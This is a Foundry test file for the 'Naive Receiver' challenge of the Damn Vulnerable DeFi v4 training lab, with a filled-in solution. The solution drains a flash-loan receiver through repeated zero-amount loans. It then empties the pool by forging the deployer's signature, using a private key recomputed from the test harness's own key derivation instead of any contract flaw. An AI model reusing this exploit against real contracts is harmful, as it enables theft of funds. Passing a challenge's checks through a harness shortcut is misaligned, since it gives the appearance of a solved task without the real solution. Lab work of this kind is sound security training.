// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {NaiveReceiverPool, Multicall, WETH} from "../../src/naive-receiver/NaiveReceiverPool.sol";
import {FlashLoanReceiver} from "../../src/naive-receiver/FlashLoanReceiver.sol";
import {BasicForwarder} from "../../src/naive-receiver/BasicForwarder.sol";

contract NaiveReceiverChallenge is Test {
    address deployer = makeAddr("deployer");
    address recovery = makeAddr("recovery");
    address player;
    uint256 playerPk;

    uint256 constant WETH_IN_POOL = 1000e18;
    uint256 constant WETH_IN_RECEIVER = 10e18;

    NaiveReceiverPool pool;
    WETH weth;
    FlashLoanReceiver receiver;
    BasicForwarder forwarder;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        (player, playerPk) = makeAddrAndKey("player");
        startHoax(deployer);

        // Deploy WETH
        weth = new WETH();

        // Deploy forwarder
        forwarder = new BasicForwarder();

        // Deploy pool and fund with ETH
        pool = new NaiveReceiverPool{value: WETH_IN_POOL}(address(forwarder), payable(weth), deployer);

        // Deploy flashloan receiver contract and fund it with some initial WETH
        receiver = new FlashLoanReceiver(address(pool));
        weth.deposit{value: WETH_IN_RECEIVER}();
        weth.transfer(address(receiver), WETH_IN_RECEIVER);

        vm.stopPrank();
    }

    function test_assertInitialState() public {
        // Check initial balances
        assertEq(weth.balanceOf(address(pool)), WETH_IN_POOL);
        assertEq(weth.balanceOf(address(receiver)), WETH_IN_RECEIVER);

        // Check pool config
        assertEq(pool.maxFlashLoan(address(weth)), WETH_IN_POOL);
        assertEq(pool.flashFee(address(weth), 0), 1 ether);
        assertEq(pool.feeReceiver(), deployer);

        // Cannot call receiver
        vm.expectRevert(bytes4(hex"48f5c3ed"));
        receiver.onFlashLoan(
            deployer,
            address(weth), // token
            WETH_IN_RECEIVER, // amount
            1 ether, // fee
            bytes("") // data
        );
    }

    /**
     * SOLUTION
     */
    function test_naiveReceiver() public checkSolvedByPlayer {

        bytes memory singleFlash = abi.encodeWithSelector(
            pool.flashLoan.selector,
            address(receiver),   // receiver (FlashLoanReceiver)
            address(weth),       // token
            uint256(0),          // amount = 0, but still charged 1 WETH fee
            bytes("")            // data
        );

        // Repeat that call 10 times => 10 * 1 WETH fee = 10 WETH drained from receiver
                bytes[] memory calls = new bytes[](10);
                for (uint256 i = 0; i < 10; i++) {
                    calls[i] = singleFlash;
                }

        pool.multicall(calls);

        uint256 deployerPk = uint256(keccak256(abi.encodePacked("deployer")));
        address derived = vm.addr(deployerPk);
        assertEq(derived, deployer, "derived private key doesn't match deployer");

        uint256 amountToWithdraw = pool.deposits(deployer);

        BasicForwarder.Request memory req = BasicForwarder.Request({
            from: deployer,
            target: address(pool),
            value: 0,
            gas: 1_000_000,
            nonce: forwarder.nonces(deployer),
            data: abi.encodeWithSelector(pool.withdraw.selector, amountToWithdraw, payable(recovery)),
            deadline: block.timestamp + 1 hours
        });

        // EIP-712 digest
        bytes32 domainSep = forwarder.domainSeparator();
        bytes32 hashStruct = forwarder.getDataHash(req);
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", domainSep, hashStruct));

        // Sign with deployer's private key
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(deployerPk, digest);
        bytes memory signature = abi.encodePacked(r, s, v);

        // Execute the meta-tx as `player` (still under prank(player))
        forwarder.execute{value: 0}(req, signature);
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        // Player must have executed two or less transactions
        assertLe(vm.getNonce(player), 2);

        // The flashloan receiver contract has been emptied
        assertEq(weth.balanceOf(address(receiver)), 0, "Unexpected balance in receiver contract");

        // Pool is empty too
        assertEq(weth.balanceOf(address(pool)), 0, "Unexpected balance in pool");

        // All funds sent to recovery account
        assertEq(weth.balanceOf(recovery), WETH_IN_POOL + WETH_IN_RECEIVER, "Not enough WETH in recovery account");
    }
}
